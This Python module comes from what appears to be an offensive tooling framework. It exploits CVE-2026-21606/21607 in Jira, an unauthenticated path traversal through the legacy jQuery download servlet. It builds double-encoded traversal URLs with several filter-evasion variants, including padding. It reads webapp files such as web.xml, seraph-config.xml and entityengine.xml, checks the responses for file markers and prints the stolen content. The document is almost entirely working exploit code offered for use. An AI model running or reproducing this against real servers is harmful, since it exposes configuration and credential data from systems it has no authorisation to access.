#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-21606 / CVE-2026-21607 — read Jira webapp files via jQuery servlet forward."""

from __future__ import annotations

import hashlib

from kittysploit import *
from lib.protocols.http.http_client import Http_client

LEGACY_URLS = {
    "resources": "/download/resources/com.atlassian.plugins.jquery:jquery/jquery.js",
    "batch": (
        "/download/batch/com.atlassian.plugins.jquery:jquery/"
        "com.atlassian.plugins.jquery:jquery.js"
    ),
}

VARIANTS = {
    "plain": ("/", 5),
    "param": (";a/", 5),
    "question": ("%253F/", 5),
    "hash": ("%2523/", 5),
    "semicolon": ("%253B/", 5),
    "pad": (None, 0),
}

DEFAULT_FILE = "WEB-INF/web.xml"
DEFAULT_PAD = 7800
DEFAULT_SEGMENT = 1400

MARKERS = (
    ("web.xml", b"<web-app"),
    ("seraph-config.xml", b"<security-config"),
    ("entityengine.xml", b"<entity-engine"),
    ("jira-application.properties", b"# Do not modify"),
    ("jpm.xml", b"<jira-properties"),
    ('package.json', b'"name":'),
    (".jar", b"PK\x03\x04"),
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Jira CVE-2026-21606 arbitrary file read",
        "description": (
            "Reads files relative to the Jira web application root (WEB-INF, etc.) "
            "through the Legacy jQuery provider forward (CVE-2026-21606 / 21607)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-21606", "CVE-2026-21607"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-21606",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-21607",
        ],
        "tags": ["jira", "atlassian", "lfi", "unauth", "cve-2026-21606", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/jira_cve_2026_21606_detect"],
            },
        },
    }

    file = OptString(DEFAULT_FILE, "Path relative to Jira webapp root", True)
    legacy_key = OptString("resources", "Legacy jQuery URL (resources|batch)", False)
    variant = OptString("plain", "Path variant (plain|param|question|hash|semicolon|pad)", False)
    try_all = OptBool(False, "Try every variant until one succeeds", False)
    pad = OptInteger(DEFAULT_PAD, "Inert bytes for pad variant", False, advanced=True)
    segment = OptInteger(DEFAULT_SEGMENT, "Bytes per pad segment", False, advanced=True)

    @staticmethod
    def _encode_target(target: str) -> str:
        out: list[str] = []
        for byte in target.strip("/").encode("utf-8"):
            ch = chr(byte)
            if (ch.isascii() and ch.isalnum()) or ch in "-._~":
                out.append(ch)
            else:
                out.append("%%25%02X" % byte)
        return "".join(out)

    @classmethod
    def _exploit_path(
        cls,
        legacy: str,
        variant: str,
        pad: int,
        segment: int,
        target: str,
    ) -> str:
        prefix, hops = VARIANTS[variant]
        if prefix is None:
            full, rest = divmod(max(int(pad), 1), max(int(segment), 1))
            segments = ["A" * int(segment)] * full + (["A" * rest] if rest else [])
            prefix = "/%s/" % "/".join(segments)
            hops = 5 + len(segments)
        return "%s%s%s%s" % (
            legacy,
            prefix,
            "..%252f" * hops,
            cls._encode_target(target),
        )

    @staticmethod
    def _marker_for(target: str) -> bytes | None:
        for suffix, marker in MARKERS:
            if target.endswith(suffix):
                return marker
        return None

    def _legacy_path(self) -> str:
        base = (self.path or "/").rstrip("/")
        key = str(self.legacy_key or "resources").strip()
        if key not in LEGACY_URLS:
            key = "resources"
        return f"{base}{LEGACY_URLS[key]}"

    def _fetch(self, path: str) -> tuple[int, bytes]:
        r = self.http_request("GET", path, allow_redirects=False)
        if not r:
            return 0, b""
        return int(r.status_code or 0), r.content or b""

    def _run_one(
        self,
        variant: str,
        target: str,
        control_sha: str | None,
    ) -> tuple[bool, int, bytes, str]:
        path = self._exploit_path(
            self._legacy_path(),
            variant,
            int(self.pad or DEFAULT_PAD),
            int(self.segment or DEFAULT_SEGMENT),
            target,
        )
        status, body = self._fetch(path)
        if status == 403:
            return False, status, body, "HTTP 403 (blocked before application)"
        if status != 200:
            return False, status, body, f"HTTP {status}"
        if control_sha and hashlib.sha256(body).hexdigest() == control_sha:
            return False, status, body, "legacy jQuery script only (no forward traversal)"
        marker = self._marker_for(target)
        if marker is not None and marker not in body:
            return False, status, body, f"HTTP 200 but body does not match {target!r}"
        if marker is None and not body:
            return False, status, body, "empty body"
        if target != DEFAULT_FILE and marker is None:
            probe_path = self._exploit_path(
                self._legacy_path(),
                variant,
                int(self.pad or DEFAULT_PAD),
                int(self.segment or DEFAULT_SEGMENT),
                DEFAULT_FILE,
            )
            probe_status, probe_body = self._fetch(probe_path)
            if probe_status == 200 and b"<web-app" in probe_body:
                return (
                    True,
                    status,
                    body,
                    f"traversal works; {target} returned HTTP {status}",
                )
            return False, status, body, f"could not confirm traversal for {target}"
        detail = f"read {target} via variant {variant}"
        if marker is not None:
            detail += f" (marker {marker!r})"
        return True, status, body, detail

    def run(self):
        target = str(self.file or DEFAULT_FILE).strip() or DEFAULT_FILE
        legacy = self._legacy_path()
        control_status, control_body = self._fetch(legacy)
        control_sha = (
            hashlib.sha256(control_body).hexdigest() if control_status == 200 else None
        )
        print_status(f"control GET {legacy} -> HTTP {control_status}, {len(control_body)} bytes")

        variants = list(VARIANTS) if self._to_bool(self.try_all) else [str(self.variant or "plain").strip()]
        for name in variants:
            if name not in VARIANTS:
                print_error(f"unknown variant {name!r}")
                continue
            ok, status, body, detail = self._run_one(name, target, control_sha)
            if self._to_bool(self.try_all):
                sym = "+" if ok else "-"
                print_status(f"[{sym}] {name}: HTTP {status}, {len(body)} bytes — {detail}")
            if not ok:
                continue
            preview = "".join(chr(b) if 32 <= b < 127 else "." for b in body[:240])
            print_success(f"CVE-2026-21606 — {detail}")
            print_status(preview)
            self.set_info(
                severity="critical",
                cve="CVE-2026-21606",
                file=target,
                variant=name,
                bytes_read=len(body),
            )
            return True

        print_error("No variant returned the requested file (patched, WAF, or wrong context path)")
        return False